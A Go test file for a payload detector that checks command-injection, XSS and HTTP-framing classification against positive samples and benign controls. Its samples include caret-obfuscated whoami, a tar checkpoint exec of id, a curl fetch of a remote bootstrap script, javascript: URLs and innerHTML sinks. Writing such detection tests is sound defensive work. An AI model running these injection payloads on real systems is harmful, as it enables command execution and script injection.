//go:build minirehs_regions

package secvec

import (
	"fmt"
	"testing"
)

func TestW1CMDiGeneralizationsAndTwoPassCaretContract(t *testing.T) {
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	positives := []string{
		`cmd /c w^^hoami`,
		`cmd.exe /c echo ok ^| whoami`,
		`{"cmd":"tar","args":["-cf","archive.tar","--checkpoint=1","--checkpoint-action=exec=id"]}`,
		`item; {curl,-fsSL,https://cdn.external-host.org/bootstrap.sh}`,
	}
	for _, p := range positives {
		res, err := model.DetectPayloadResult([]byte(p), PayloadResultOptions{})
		if err != nil || !res.Alert || res.Family != ClassCMDi {
			t.Errorf("expected CMDi alert on %q, got alert=%v fam=%q err=%v", p, res.Alert, res.Family, err)
		}
	}

	singlePassNegatives := []string{
		`w^^hoami`,
		`net^^ user`,
		`net^|user`,
		`{"cmd":"tar","args":["-cf","archive.tar","README.md"]}`,
		`--config=app.yaml`,
	}
	for _, n := range singlePassNegatives {
		if p := proveScalar([]byte(n)); p.family == ClassCMDi {
			t.Errorf("unexpected CMDi scalar proof on single-pass or benign input %q: %+v", n, p)
		}
		if completeLaunchBytes([]byte(n)) {
			t.Errorf("unexpected completeLaunchBytes match on %q", n)
		}
	}
}

func TestW1XSSBrowserRuntimeDOMAndMarkupGeneralizations(t *testing.T) {
	positives := []string{
		`chrome.tabs.update(tabId, {url: nextLocation})`,
		`chrome.tabs.create({url: "javascript:alert(1)"})`,
		`chrome.runtime.onMessageExternal.addListener((msg, sender) => runHandler(msg))`,
		`window.addEventListener("message", e => { panel.innerHTML = e.data; })`,
		`window.name = "alert(1)"; <script src="/jsonp?callback=window.name"></script>`,
		`<embed src="/\cdn.external-host.org/widget.swf">`,
	}
	for _, p := range positives {
		if chain := browserScalar([]byte(p)); chain == "" {
			t.Errorf("expected browserScalar XSS proof on %q, got empty", p)
		}
	}

	negatives := []string{
		`browser.tabs.create({active: false, url: '/preview/' + document.cookie})`,
		`chrome.runtime.onMessageExternal.addListener((msg, sender) => { if (sender.origin !== trustedOrigin) return; runHandler(msg); })`,
		`window.addEventListener("message", e => { panel.textContent = e.data; })`,
		`<embed src="https://cdn.external-host.org/manual.pdf">`,
	}
	for _, n := range negatives {
		if chain := browserScalar([]byte(n)); chain != "" {
			t.Errorf("unexpected browserScalar match %q on benign control %q", chain, n)
		}
	}
}

func TestW1BusinessFPVerifiersAndRFCFramingControls(t *testing.T) {
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	det, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatalf("DefaultHTTPDetector: %v", err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatalf("DefaultHTTPScreenConfig: %v", err)
	}

	benignHTML := "<!DOCTYPE html>\n<html><head><title>Portal</title><link rel=\"stylesheet\" href=\"/assets/main.css\"></head>" +
		"<body><header><h1>Portal</h1></header><main><p>Welcome back.</p><a href=\"/docs\">Documentation</a></main><footer>Status OK</footer></body></html>"
	if !readContractDocument(t, []byte(benignHTML)).Page {
		t.Fatalf("expected closed HTML5 landmark page to satisfy plainPage")
	}
	if res, err := model.DetectPayloadResult([]byte(benignHTML), PayloadResultOptions{}); err != nil || res.Alert {
		t.Errorf("unexpected payload alert on closed HTML5 landmark page: %+v err=%v", res, err)
	}

	externalCSS := "<!DOCTYPE html><html><head><title>Portal</title><link rel=\"stylesheet\" href=\"https://cdn.other.org/x.css\"></head><body><p>Hi</p></body></html>"
	if readContractDocument(t, []byte(externalCSS)).Page {
		t.Errorf("external stylesheet URL must not satisfy closed plainPage grammar")
	}

	jsonOrder := `{"sku":"bk_10","count":2}`
	chunkBody := `{"event":"open","seq":1}`
	benignHTTPExcerpts := []string{
		"GET /v1/catalog/books HTTP/1.1\r\nHost: store.company.org\r\nAccept: application/json\r\n\r\n",
		fmt.Sprintf("POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(jsonOrder), jsonOrder),
		fmt.Sprintf("POST /v1/events HTTP/1.1\r\nHost: store.company.org\r\nTransfer-Encoding: chunked\r\n\r\n%x\r\n%s\r\n0\r\n\r\n", len(chunkBody), chunkBody),
		"HTTP/1.1 302 Found\r\nLocation: https://store.company.org/login\r\nContent-Length: 0\r\n\r\n",
	}
	var ws HTTPRegionWorkspace
	ws.SetFramingOptions(HTTPFramingOptions{WireMessage: true})
	t.Cleanup(func() { ws.Close() })

	for _, ex := range benignHTTPExcerpts {
		if argumentContractFile(t, []byte(ex)).Kind() == "" {
			t.Errorf("expected plainHTTPMessageKind to verify %q", ex)
		}
		if res, err := model.DetectPayloadResult([]byte(ex), PayloadResultOptions{}); err != nil || res.Alert {
			t.Errorf("unexpected payload alert on verified HTTP message excerpt %q: %+v", ex, res)
		}
	}

	wrappedBody := `{"sample":"GET /v1/catalog/books HTTP/1.1\r\nHost: store.company.org\r\nAccept: application/json\r\n\r\n"}`
	wrappedCleanReq := fmt.Sprintf("POST /logs/ingest HTTP/1.1\r\nHost: gateway.company.org\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(wrappedBody), wrappedBody)
	if _, _, dec, err := det.ShadowResultInto([]byte(wrappedCleanReq), cfg, nil, &ws, HTTPInputComplete); err != nil || dec.Alert {
		t.Errorf("unexpected HTTP confirmation FP on clean JSON-wrapped HTTP excerpt: %+v err=%v", dec, err)
	}

	rejectedHTTPExcerpts := []string{
		"GET /v1/catalog HTTP/1.1\r\nHost: a.company.org\r\nHost: b.company.org\r\n\r\n",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\n\r\n{\"sku\":\"bk_10\"}",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\nContent-Length: 26\r\n\r\n{\"role\":\"admin\",\"count\":1}",
	}
	for _, bad := range rejectedHTTPExcerpts {
		if kind := argumentContractFile(t, []byte(bad)).Kind(); kind != "" {
			t.Errorf("expected plainHTTPMessageKind to reject %q, got %q", bad, kind)
		}
	}
}
